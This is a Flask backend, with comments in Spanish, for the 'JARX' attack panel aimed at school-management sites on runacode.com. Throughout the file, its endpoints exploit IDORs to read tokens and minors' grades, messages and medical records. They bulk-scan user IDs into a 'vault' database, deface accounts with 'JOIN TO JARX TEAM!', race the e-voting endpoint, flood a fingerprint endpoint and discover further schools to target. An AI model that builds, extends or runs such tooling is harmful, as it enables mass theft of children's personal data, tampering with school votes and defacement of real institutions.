        out.append({"path": p, "status": r.get("status"), "len": r.get("raw_len"),
                    "debug": {"exception": (re.search(r'<h1[^>]*>(.*?)</h1>', body, re.S).group(1)
                                            if re.search(r'<h1[^>]*>(.*?)</h1>', body, re.S) else "")[:200],
                              "server_paths": sorted(set(re.findall(r'/data/html/[A-Za-z0-9_./-]+', body)))[:8]}
                    if r.get("status", 0) >= 500 and len(body) > 1000 else None})
    return jsonify(ok=True, results=out)


@app.route("/api/probe/whoops", methods=["POST"])
def whoops():
    err = gate("whoops")
    if err: return err
    return jsonify(**proxy("POST", target_base() + "/runapimovil/public/loginmovil", s=anon(),
                           data={"usuario": "invalid", "password[]": "x", "newapp": "2"}))


@app.route("/api/probe/headers", methods=["POST"])
def headers():
    err = gate("headers")
    if err: return err
    b = target_base()
    out = []
    for u in [b + "/public/login", b + "/public/votoelectronico/261", b + "/runapimovil/public/"]:
        r = proxy("GET", u, s=anon())
        have = {k.lower() for k in r.get("headers", {})}
        out.append({"url": u, "status": r.get("status"), "server": r.get("server"),
                    "missing": sorted({"content-security-policy", "x-frame-options",
                                       "referrer-policy", "permissions-policy"} - have),
                    "set_cookie": r.get("headers", {}).get("Set-Cookie", "")})
    return jsonify(ok=True, results=out)


@app.route("/api/probe/fingerprint", methods=["POST"])
def fingerprint():
    err = gate("fingerprint")
    if err: return err
    fp = request.get_json(force=True).get("fingerprint") or "jarx-probe"
    return jsonify(**proxy("POST", target_base() + "/public/fingerprint", s=anon(),
                           headers={"Content-Type": "application/json"}, json_body={"fingerprint": fp}))


@app.route("/api/fingerprint/special", methods=["POST"])
def fp_special():
    err = gate("fingerprint", "admin")
    if err: return err
    p = os.path.join(HERE, "fingerprint_poc.py")
    if not os.path.isfile(p):
        return jsonify(ok=False, error="fingerprint_poc.py no encontrado"), 500
    b = request.get_json(force=True)
    cmd = [sys.executable, "-u", p, "--count", str(max(1, min(int(b.get("count") or 100), 1000000))),
           "--workers", str(max(1, min(int(b.get("workers") or 2), 8))),
           "--delay", str(max(0.05, float(b.get("delay") or 0.1))),
           "--timeout", str(max(1, float(b.get("timeout") or 15)))]
    if b.get("prefix"): cmd += ["--prefix", str(b["prefix"])[:80]]
    if b.get("dry_run"): cmd.append("--dry-run")
    try:
        proc = subprocess.run(cmd, cwd=HERE, capture_output=True, text=True, timeout=300)
        return jsonify(ok=proc.returncode == 0, exit_code=proc.returncode, output=proc.stdout + proc.stderr)
    except subprocess.TimeoutExpired:
        return jsonify(ok=False, error="Timeout"), 504


@app.route("/api/probe/cambiadatos", methods=["POST"])
@app.route("/api/name/forms", methods=["POST"])
def name_forms():
    err = gate("cambiadatos")
    if err: return err
    uid = str(request.get_json(force=True).get("id") or "541")
    r = proxy("GET", f"{target_base()}/public/cambiadatos/{urllib.parse.quote(uid)}/edit", s=get_session(sid()))
    soup = BeautifulSoup(r.get("text", ""), "html.parser")
    form = soup.find("form")
    fields = {i.get("name"): i.get("value", "") for i in form.find_all("input", {"name": True})} if form else {}
    return jsonify(ok=True, status=r.get("status"), form_action=form.get("action") if form else "",
                   fields=fields, csrf=fields.get("_token"),
                   nombresusu=fields.get("nombresusu"), apellidosusu=fields.get("apellidosusu"))


@app.route("/api/name/change", methods=["POST"])
def name_change():
    err = gate("name")
    if err: return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "541")
    s = get_session(sid())
    r0 = proxy("GET", f"{target_base()}/public/cambiadatos/{urllib.parse.quote(uid)}/edit", s=s)
    soup = BeautifulSoup(r0.get("text", ""), "html.parser")
    form = soup.find("form")
    fields = {i.get("name"): i.get("value", "") for i in form.find_all("input", {"name": True})} if form else {}
    if not fields.get("_token"):
        return jsonify(ok=False, error="No se obtuvo formulario/_token (verifica Sesión objetivo)"), 401
    before = {"nombresusu": fields.get("nombresusu"), "apellidosusu": fields.get("apellidosusu")}
    fields["_method"] = "PUT"
    fields["nombresusu"] = str(b.get("name") or "JOIN TO JARX TEAM!")
    if b.get("surname"):
        fields["apellidosusu"] = str(b["surname"])
    elif b.get("change_surname", True):
        fields["apellidosusu"] = fields["nombresusu"]
    action = form.get("action") if form else ""
    post = target_base() + action if action.startswith("/") else f"{target_base()}/public/cambiadatos/{urllib.parse.quote(uid)}"
    r = proxy("POST", post, s=s, data=fields,
              headers={"Referer": f"{target_base()}/public/cambiadatos/{uid}/edit"})
    chk = proxy("GET", f"{target_base()}/public/buscarusuario/{urllib.parse.quote(uid)}", s=s)
    rec = parse_json(chk.get("text", "")) or {}
    applied = rec.get("nombresusu") == fields["nombresusu"]
    return jsonify(ok=applied, id=uid, post_status=r.get("status"),
                   before=before, sent={"nombresusu": fields["nombresusu"],
                                        "apellidosusu": fields.get("apellidosusu")},
                   verified={"id": rec.get("id"), "nombresusu": rec.get("nombresusu"),
                             "apellidosusu": rec.get("apellidosusu")})


@app.route("/api/name/raid", methods=["POST"])
def name_raid():
    return jsonify(ok=False, error="Los raids solo aplican a imágenes subidas; el cambio de nombres es self-service"), 403


@app.route("/api/probe/voting", methods=["POST"])
def voting():
    err = gate("voting")
    if err: return err
    b = request.get_json(force=True)
    p = b.get("path", "/public/votoelectronico/261")
    r = proxy("GET", target_base() + p, s=get_session(sid()))
    return jsonify(**r, csp_present="Content-Security-Policy" in r.get("headers", {}))


@app.route("/api/web", methods=["POST"])
def web():
    err = gate("web")
    if err: return err
    b = request.get_json(force=True)
    p = b.get("path", "")
    p = p if p.startswith("/") else "/" + p
    method = (b.get("method") or "GET").upper()
    params = dict(b.get("params") or {})
    form = dict(b.get("form") or {})
    headers = {}
    if b.get("token"):
        params["token"] = b["token"]
        form["token"] = b["token"]
    if b.get("session_cookie"):
        headers["Cookie"] = b["session_cookie"]
    return jsonify(**proxy(method, target_base() + p, s=get_session(sid()), headers=headers,
                           params=params if method == "GET" else None,
                           data=form if method == "POST" else None))


# ── new findings §3.14–§3.23 ───────────────────────────────────────────────
@app.route("/api/v2/cedula/anon", methods=["POST"])
def v2_cedula():
    err = gate("anon_cedula")
    if err: return err
    b = request.get_json(force=True)
    ced = str(b.get("cedula") or "").strip()
    mode = b.get("mode", "user")
    paths = {"user": f"/public/buscar-representante-web/{urllib.parse.quote(ced)}",
             "student": f"/public/buscar-estudiante-web/{urllib.parse.quote(ced)}",
             "billing": f"/public/buscar_documento_usuariocliente_formulario?valor={urllib.parse.quote(ced)}&tipo_identificacion=1",
             "auth": f"/public/buscar_representante/{urllib.parse.quote(ced)}"}
    if mode not in paths: return jsonify(ok=False, error="modo inválido"), 400
    s = get_session(sid()) if mode == "auth" else anon()
    r = proxy("GET", target_base() + paths[mode], s=s)
    p = parse_json(r.get("text", ""))
    out = {"ok": r.get("ok", False), "status": r.get("status"), "raw_len": r.get("raw_len"), "mode": mode}
    if isinstance(p, dict):
        rec = p.get("data") if isinstance(p.get("data"), dict) else p
        out.update(fields=len(rec), id=rec.get("id"), login=rec.get("login"),
                   token_len=len(str(rec.get("token") or "")), has_token=bool(rec.get("token")),
                   token=rec.get("token") if b.get("show_token") else None,
                   sample_keys=list(rec.keys())[:20], message=p.get("message"))
    elif isinstance(p, list):
        rec = p[1] if len(p) > 1 and isinstance(p[1], dict) else {}
        out.update(elements=len(p), fields=len(rec), path=rec.get("path"))
    return jsonify(out)


@app.route("/api/v2/mobile/detail-bola", methods=["POST"])
def v2_detail():
    err = gate("msg_detail")
    if err: return err
    b = request.get_json(force=True)
    r = proxy("GET", target_base() + "/runapimovil/public/comunicacionesleerrepresentantemovil", s=anon(),
              params={"idcabecera": str(b.get("idcabecera") or ""), "idanolectivo": "40",
                      "idestudiante": str(b.get("student_a") or "261"), "newapp": "2",
                      "token": b.get("token") or ""})
    p = parse_json(r.get("text", "")) or {}
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   code=p.get("code") if isinstance(p, dict) else None,
                   has_detail=bool(p.get("detallecomunicacion")) if isinstance(p, dict) else False)


@app.route("/api/v2/web/message-bola", methods=["POST"])
def v2_web_msg():
    err = gate("comms")
    if err: return err
    b = request.get_json(force=True)
    cab = str(b.get("idcabecera") or "")
    r = proxy("GET", target_base() + "/public/comunicacionesleerrepresentante",
              s=get_session(sid()),
              params={"idcabecera": cab, "tipousuario": "0", "estado": "0", "tipo": "0",
                      "materia": "0", "nombrebusqueda": "Enviadas", "desdecomunicacion": "0",
                      "curso": "0", "idestudiante": str(b.get("idestudiante") or "261"), "idprofesor": "0"})
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   has_subject="Asunto" in r.get("text", ""), echoes_id=cab in r.get("text", ""))


@app.route("/api/v2/mobile/tasks-bola", methods=["POST"])
def v2_tasks():
    err = gate("tasks_bola")
    if err: return err
    b = request.get_json(force=True)
    r = proxy("GET", target_base() + "/runapimovil/public/vertarearepresentantemovil", s=anon(),
              params={"tipo": str(b.get("tipo") or "2"), "idanolectivo": "40",
                      "idestudiante": str(b.get("student_a") or "261"), "top": "0",
                      "newapp": "2", "token": b.get("token") or ""})
    p = parse_json(r.get("text", "")) or {}
    datos = p.get("datos") if isinstance(p, dict) else None
    ids = {str(row[k]) for row in datos if isinstance(row, dict)
           for k in ("id", "idtareaencabezado") if row.get(k) is not None} if isinstance(datos, list) else set()
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   code=p.get("code") if isinstance(p, dict) else None,
                   rows=len(datos) if isinstance(datos, list) else 0, unique_ids=len(ids))


@app.route("/api/v2/mobile/grades-bola", methods=["POST"])
def v2_grades():
    err = gate("grades_bola")
    if err: return err
    b = request.get_json(force=True)
    table = {
        "parciales_total": ("vernotasparcialesrepresentantetotalmovil",
                            {"id": b.get("id") or "500", "idestudiante": b.get("student_a") or "261",
                             "idcurso": b.get("idcurso") or "272"}),
        "quimestrales_total": ("vernotasquimestralesrepresentantetotalmovil",
                               {"id": b.get("id") or "500", "idestudiante": b.get("student_a") or "261",
                                "idcurso": b.get("idcurso") or "272"}),
        "parciales_detalle": ("vernotasparcialesdetallemovil",
                              {"id": b.get("id") or "500", "idcursomateria": b.get("idcursomateria") or "759",
                               "idestudiante": b.get("student_a") or "261",
                               "idcurso": b.get("idcurso") or "272"}),
    }
    ep = b.get("endpoint", "parciales_total")
    if ep not in table: return jsonify(ok=False, error="endpoint inválido"), 400
    name, params = table[ep]
    params.update({"idanolectivo": "40", "newapp": "2", "token": b.get("token") or ""})
    r = proxy("GET", target_base() + "/runapimovil/public/" + name, s=anon(), params=params)
    p = parse_json(r.get("text", "")) or {}
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"), endpoint=name,
                   code=p.get("code") if isinstance(p, dict) else None,
                   keys=list(p.keys())[:12] if isinstance(p, dict) else [])


@app.route("/api/v2/medical/idor", methods=["POST"])
def v2_medical():
    err = gate("medical")
    if err: return err
    uid = str(request.get_json(force=True).get("id") or "245")
    r = proxy("GET", f"{target_base()}/public/medico/{urllib.parse.quote(uid)}", s=get_session(sid()))
    body = r.get("text", "")
    soup = BeautifulSoup(body, "html.parser")
    form = soup.find("form")
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   medical_view="Ficha médica" in body, has_conadis="onadis" in body,
                   hidden={i.get("name"): i.get("value") for i in soup.find_all("input", {"name": True})
                           if i.get("name") in ("id0", "iddece")},
                   form_action=form.get("action") if form else "")


@app.route("/api/v2/teacher/supervision", methods=["POST"])
def v2_teacher():
    err = gate("teacher_sup")
    if err: return err
    b = request.get_json(force=True)
    ep = b.get("endpoint", "supervision-destinatarios")
    allowed = ("supervision-cursos", "supervision-destinatarios", "supervision-estudiante",
               "supervision-tareas", "supervision-tareas-detalle",
               "supervision-comunicaciones", "supervision-comunicacion-leer")
    if ep not in allowed: return jsonify(ok=False, error="endpoint inválido"), 400
    params = {"idanolectivo": "40", "newapp": "2", "token": b.get("token") or ""}
    for k in ("curso", "id", "idestudiante", "tipo", "idcabecera"):
        if b.get(k) is not None: params[k] = str(b[k])
    r = proxy("GET", target_base() + "/runapimovil/public/" + ep, s=anon(), params=params)
    p = parse_json(r.get("text", "")) or {}
    out = {"ok": True, "endpoint": ep, "status": r.get("status"), "len": r.get("raw_len"),
           "code": p.get("code") if isinstance(p, dict) else None}
    if isinstance(p, dict):
        for k in ("datos", "datoscomunicacion", "detallecomunicacion", "estudiante", "representante"):
            v = p.get(k)
            if isinstance(v, list): out[k + "_rows"] = len(v)
            elif isinstance(v, dict): out[k + "_fields"] = len(v)
    return jsonify(out)


# ── utility probes ─────────────────────────────────────────────────────────
@app.route("/api/probe/mass-assign", methods=["POST"])
def mass_assign():
    err = gate("mass_assign")
    if err: return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "541")
    r0 = proxy("GET", f"{target_base()}/public/cambiadatos/{uid}/edit", s=get_session(sid()))
    soup = BeautifulSoup(r0.get("text", ""), "html.parser")
    fields = {i.get("name"): i.get("value", "") for i in soup.find_all("input", {"name": True})}
    extra = dict(b.get("fields") or {})
    fields.update({k: str(v) for k, v in extra.items()})
    r = proxy("POST", target_base() + (soup.find("form").get("action") if soup.find("form") else f"/public/cambiadatos/{uid}"),
              s=get_session(sid()), data=fields)
    after = parse_json(proxy("GET", f"{target_base()}/public/buscarusuario/{uid}", s=get_session(sid())).get("text", "")) or {}
    return jsonify(ok=True, status=r.get("status"),
                   accepted={k: after.get(k) for k in extra if after.get(k) == str(extra[k])},
                   rejected=[k for k in extra if k not in after or after.get(k) != str(extra[k])])


@app.route("/api/probe/ssrf", methods=["POST"])
def ssrf():
    err = gate("ssrf", "admin")
    if err: return err
    url = str(request.get_json(force=True).get("url") or "").strip()
    parsed = urllib.parse.urlparse(url)
    host = (parsed.hostname or "").lower()
    if parsed.scheme not in ("http", "https") or not host or parsed.username or parsed.password:
        return jsonify(ok=False, error="URL no permitida"), 400
    try:
        port = parsed.port
    except ValueError:
        return jsonify(ok=False, error="URL no permitida"), 400
    port = port or (443 if parsed.scheme == "https" else 80)
    try:
        addresses = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)
    except socket.gaierror:
        return jsonify(ok=False, error="Host no resoluble"), 400
    resolved = set()
    for family, _, _, _, sockaddr in addresses:
        if family not in (socket.AF_INET, socket.AF_INET6):
            continue
        ip = ipaddress.ip_address(sockaddr[0])
        if not ip.is_global:
            return jsonify(ok=False, error="URL no permitida"), 400
        resolved.add(ip)
    if not resolved:
        return jsonify(ok=False, error="URL no permitida"), 400
    return jsonify(**proxy("GET", url, s=anon(), timeout=8))


@app.route("/api/probe/cors", methods=["POST"])
def cors():
    err = gate("cors")
    if err: return err
    b = target_base()
    out = []
    for u in (b + "/public/votoelectronico/261", b + "/public/buscarusuario/1",
              b + "/runapimovil/public/tiemporestanteleccion/1"):
        r = proxy("GET", u, s=anon(), headers={"Origin": "https://evil.jarx.example"})
        acao = r.get("headers", {}).get("Access-Control-Allow-Origin", "")
        out.append({"url": u, "status": r.get("status"), "acao": acao,
                    "acac": r.get("headers", {}).get("Access-Control-Allow-Credentials", ""),
                    "vulnerable": acao in ("*", "https://evil.jarx.example")})
    return jsonify(ok=True, results=out)


@app.route("/api/probe/redirect", methods=["POST"])
def redirect_probe():
    err = gate("redirect")
    if err: return err
    b = request.get_json(force=True)
    tgt = b.get("target") or "https://evil.jarx.example/pwn"
    r = proxy("GET", target_base() + (b.get("path") or "/public/redirect"), s=anon(),
              params={b.get("param") or "next": tgt})
    loc = r.get("headers", {}).get("Location", "")
    return jsonify(ok=True, status=r.get("status"), location=loc, open_redirect=tgt in loc)


@app.route("/api/probe/racer", methods=["POST"])
def racer():
    err = gate("racer", "admin")
    if err: return err
    b = request.get_json(force=True)
    n = max(1, min(int(b.get("count") or 10), 20))
    path = b.get("path") or "/public/votoelectronico/261/vote"
    method = (b.get("method") or "POST").upper()
    data = b.get("data") or {}
    with ThreadPoolExecutor(max_workers=n) as pool:
        res = list(pool.map(lambda _: proxy(method, target_base() + path, s=anon(),
                                            data=data if method != "GET" else None,
                                            params=data if method == "GET" else None), range(n)))
    sts = [r.get("status", 0) for r in res]
    return jsonify(ok=True, statuses=sts, ok_count=sum(200 <= x < 300 for x in sts), race_success=sts.count(200) > 1)


# ── Users vault ────────────────────────────────────────────────────────────
@app.route("/api/users")
def users_list():
    if not has_role("coadmin"): return jsonify(ok=False, error="Requiere coadmin"), 403
    q = request.args.get("q", "")
    return jsonify(ok=True, total=jarx_db.users_count(), users=jarx_db.list_users(q, 500))


@app.route("/api/users/<int:uid>")
def users_profile(uid):
    if not has_role("coadmin"): return jsonify(ok=False, error="Requiere coadmin"), 403
    rec = jarx_db.get_user(uid)
    return jsonify(ok=bool(rec), **(rec or {"error": "no encontrado"})), (200 if rec else 404)


@app.route("/api/users/scan", methods=["POST"])
def users_scan():
    if not has_role("coadmin"): return jsonify(ok=False, error="Requiere coadmin"), 403
    b = request.get_json(force=True)
    st = int(b.get("start") or b.get("id") or 1)
    en = int(b.get("end") or st)
    if st < 1 or en < st or en - st > 2000:
        return jsonify(ok=False, error="Rango inválido (máx 2000)"), 400
    base, s = target_base(), get_session(sid())
    saved, failed, samples = 0, 0, []
    for uid in range(st, en + 1):
        r = proxy("GET", f"{base}/public/buscarusuario/{uid}", s=s)
        rec = parse_json(r.get("text", "")) if r.get("ok") else None
        if isinstance(rec, dict) and rec.get("id") is not None:
            jarx_db.save_user(int(rec["id"]), rec)
            jarx_db.save_ue_student(base, int(rec["id"]), rec)
            saved += 1
            if len(samples) < 5:
                samples.append({"id": rec["id"], "login": rec.get("login"), "fields": len(rec)})
        else:
            failed += 1
    audit("users_scan", f"{st}-{en} saved={saved}", "info")
    return jsonify(ok=True, range=[st, en], saved=saved, failed=failed,
                   total=jarx_db.users_count(), samples=samples)


@app.route("/api/users/scan-fast", methods=["POST"])
def users_scan_fast():
    """Concurrent server-side scan of /buscarusuario/{id}: saves global + per-UE in one call."""
    if current_role() not in ROLE_RANK:
        return jsonify(ok=False, error="Sin sesión"), 403
    b = request.get_json(force=True)
    ids = [str(x).strip() for x in
           (b.get("ids") if isinstance(b.get("ids"), list) else
            re.split(r"[,\s;]+", str(b.get("ids") or ""))) if str(x).strip()]
    if b.get("start") is not None and b.get("end") is not None:
        a, z = int(b["start"]), int(b["end"])
        if a > z: a, z = z, a
        if z - a > 2000:
            return jsonify(ok=False, error="Máx 2000 IDs"), 400
        ids = [str(i) for i in range(a, z + 1)]
    ids = list(dict.fromkeys(ids))[:2000]
    if not ids:
        return jsonify(ok=False, error="Sin IDs"), 400
    workers = max(1, min(int(b.get("workers") or 8), 12))
    base, s = target_base(), get_session(sid())
    lock = threading.Lock()
    out, saved = [], 0

    def one(uid):
        nonlocal saved
        r = proxy("GET", f"{base}/public/buscarusuario/{urllib.parse.quote(uid)}",
                  s=s, timeout=12)
        rec = parse_json(r.get("text", "")) if r.get("ok") else None
        if not isinstance(rec, dict) or rec.get("id") is None:
            return {"id": uid, "status": r.get("status"), "saved": False}
        rid = int(rec["id"])
        try:
            jarx_db.save_user(rid, rec)
            jarx_db.save_ue_student(base, rid, rec)
            with lock:
                saved += 1
                if len(out) < 2000:
                    out.append(rec)
            return {"id": uid, "status": 200, "saved": True}
        except Exception as e:
            return {"id": uid, "status": 200, "saved": False, "error": redact(str(e))}

    with ThreadPoolExecutor(max_workers=workers) as pool:
        results = list(pool.map(one, ids))
    audit("scan_fast", f"{saved}/{len(ids)} ue={base}", "info")
    return jsonify(ok=True, total=len(ids), saved=saved,
                   failed=len(ids) - saved, users=out, results=results[:50],
                   ue=base, vault=jarx_db.users_count())


@app.route("/api/users/store", methods=["POST"])
def users_store():
    """Persist one captured /buscarusuario record into Neon (global vault + current UE)."""
    if not has_role("user"):
        return jsonify(ok=False, error="Sin sesión"), 403
    rec = request.get_json(force=True)
    if not isinstance(rec, dict) or rec.get("id") is None:
        return jsonify(ok=False, error="id requerido"), 400
    uid = int(rec["id"])
    jarx_db.save_user(uid, rec)
    jarx_db.save_ue_student(target_base(), uid, rec)
    return jsonify(ok=True, id=uid, ue=target_base())


@app.route("/api/ue/students")
def ue_students():
    err = gate("ue_students")
    if err: return err
    base = request.args.get("ue") or target_base()
    q = request.args.get("q", "")
    return jsonify(ok=True, ue=base, total=jarx_db.ue_students_count(base),
                   students=jarx_db.list_ue_students(base, q))


# ── admin config ───────────────────────────────────────────────────────────
@app.route("/api/lockdown", methods=["GET", "POST"])
def lockdown():
    if request.method == "POST":
        if not is_admin(): return jsonify(ok=False, error="Solo admin"), 403
        sections = set(request.get_json(force=True).get("sections") or []) & set(LOCKABLE)
        with _state_lock:
            _lockdown["sections"] = sections
        audit("lockdown", ", ".join(sorted(sections)), "warn")
    with _state_lock:
        cfg = dict(_admin_settings)
    return jsonify(ok=True, sections=sorted(_lockdown["sections"]), is_admin=is_admin(),
                   lockable=LOCKABLE, settings=cfg,
                   allow_rangs_raids=jarx_db.allow_rangs_raids() if hasattr(jarx_db, "allow_rangs_raids") else True,
                   raid_flags=jarx_db.raid_flags() if hasattr(jarx_db, "raid_flags") else {})


@app.route("/api/admin/requests")
def admin_requests():
    return jsonify(ok=True, requests=jarx_db.list_requests(),
                   allowed=jarx_db.list_allowed_with_roles(),
                   allow_rangs_raids=jarx_db.allow_rangs_raids(),
                   raid_flags=jarx_db.raid_flags())


@app.route("/api/admin/requests/decide", methods=["POST"])
def admin_decide():
    b = request.get_json(force=True)
    jarx_db.decide_request(int(b.get("id") or 0), bool(b.get("approve")), current_username())
    audit("access_decide", f"id={b.get('id')} approve={b.get('approve')}", "warn")
    return jsonify(ok=True)


@app.route("/api/admin/allowed", methods=["DELETE"])
def admin_revoke():
    jarx_db.revoke_access(request.get_json(force=True).get("username", ""))
    return jsonify(ok=True)


@app.route("/api/admin/roles", methods=["GET", "POST"])
def admin_roles():
    if request.method == "POST":
        b = request.get_json(force=True)
        try:
            jarx_db.set_role(b.get("username", ""), b.get("role", "user"))
        except Exception as e:
            return jsonify(ok=False, error=str(e)), 400
    return jsonify(ok=True, roles=list(jarx_db.ROLES), users=jarx_db.list_allowed_with_roles())


@app.route("/api/admin/admitted")
def admin_admitted():
    users = jarx_db.list_allowed_with_roles()
    act = {a["username"]: a for a in jarx_db.list_activity()}
    ues = {u["base"]: u["ue_name"] for u in jarx_db.list_ues()}
    out = []
    for u in users:
        a = act.get(u["username"], {})
        ue = a.get("ue_base") or target_base()
        out.append({**u, "ue": ue, "ue_name": ues.get(ue, ""),
                    "last_seen": a.get("last_seen"), "last_action": a.get("last_action"),
                    "hits": a.get("hits", 0)})
    return jsonify(ok=True, users=out, roles=list(jarx_db.ROLES))


@app.route("/api/admin/ues")
def admin_ues():
    return jsonify(ok=True, ues=jarx_db.list_ues())


@app.route("/api/admin/ues/import", methods=["POST"])
def admin_ues_import():
    b = request.get_json(force=True)
    content = str(b.get("content") or "")
    n = 0
    for line in content.splitlines():
        m = re.match(r"^(?P<name>.*?)\s*----\s*URL:\s*(?P<url>https?://\S+)\s+UBICACION:\s*(?P<loc>.*?)\s*$",
                     line.strip(), re.I)
        if m and re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", m.group("url").rstrip("/")):
            jarx_db.register_ue(m.group("url").rstrip("/"), m.group("name").strip(),
                                m.group("loc").strip())
            n += 1
    return jsonify(ok=True, imported=n, total=len(jarx_db.list_ues()))


@app.route("/api/admin/ues/scan", methods=["POST"])
def admin_ues_scan():
    p = os.path.join(HERE, "scan_ues.py")
    if not os.path.isfile(p): return jsonify(ok=False, error="scan_ues.py no encontrado"), 500
    b = request.get_json(force=True)
    st, en = int(b.get("start") or 1), int(b.get("end") or 5000)
    workers = max(1, min(int(b.get("workers") or 4), 8))
    out = os.path.join(HERE, "UE.json")
    cmd = [sys.executable, "-u", p, "--start", str(st), "--end", str(en),
           "--workers", str(workers), "--out", out]
    try:
        proc = subprocess.run(cmd, cwd=HERE, capture_output=True, text=True, timeout=600)
        imported = 0
        try:
            for u in json.load(open(out, encoding="utf-8")).get("ues", []):
                if re.fullmatch(r"https://[A-Za-z0-9-]+\.runacode\.com", str(u.get("url") or "")):
                    jarx_db.register_ue(u["url"], u.get("name") or "")
                    imported += 1
        except Exception:
            pass
        return jsonify(ok=proc.returncode == 0, imported=imported,
                       output=(proc.stdout + proc.stderr)[-6000:])
    except subprocess.TimeoutExpired:
        return jsonify(ok=False, error="Timeout"), 504


@app.route("/api/admin/users-activity")
def admin_users_activity():
    return jsonify(ok=True, activity=jarx_db.list_activity(), allowed=jarx_db.list_allowed_with_roles())


@app.route("/api/admin/raids", methods=["GET", "POST"])
def admin_raids():
    if request.method == "POST":
        b = request.get_json(force=True)
        if "allow_rangs_raids" in b:
            jarx_db.set_allow_rangs_raids(bool(b["allow_rangs_raids"]))
        for k, v in b.items():
            if k.startswith("raid_"):
                jarx_db.set_raid_flag(k, bool(v))
        audit("raids", json.dumps(b)[:300], "warn")
    return jsonify(ok=True, allow_rangs_raids=jarx_db.allow_rangs_raids(), flags=jarx_db.raid_flags())


@app.route("/api/admin/settings", methods=["POST"])
def admin_settings():
    b = request.get_json(force=True)
    with _state_lock:
        for k in ("kill_switch", "rate_limit_global", "proxy_timeout", "max_output"):
            if k in b: _admin_settings[k] = b[k]
    audit("settings", json.dumps(b)[:300], "warn")
    return jsonify(ok=True, settings=dict(_admin_settings))


@app.route("/api/admin/audit")
def admin_audit():
    return jsonify(ok=True, entries=_audit[-200:], db_entries=jarx_db.list_events(200))


@app.route("/api/admin/sessions")
def admin_sessions():
    with _sessions_lock:
        ss = [{"sid": k[:8], "cookies": list(v.cookies.get_dict().keys())}
              for k, v in _sessions.items()]
    with _jobs_lock:
        jj = [{"job_id": j.job_id, "running": j.running, "elapsed": int(time.time() - j.started)}
              for j in _enum_jobs.values()]
    return jsonify(ok=True, sessions=ss, jobs=jj)


@app.route("/api/admin/killall", methods=["POST"])
def admin_killall():
    with _jobs_lock:
        for j in _enum_jobs.values():
            if j.running: j.kill()
        _enum_jobs.clear()
    with _sessions_lock:
        _sessions.clear()
    return jsonify(ok=True)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
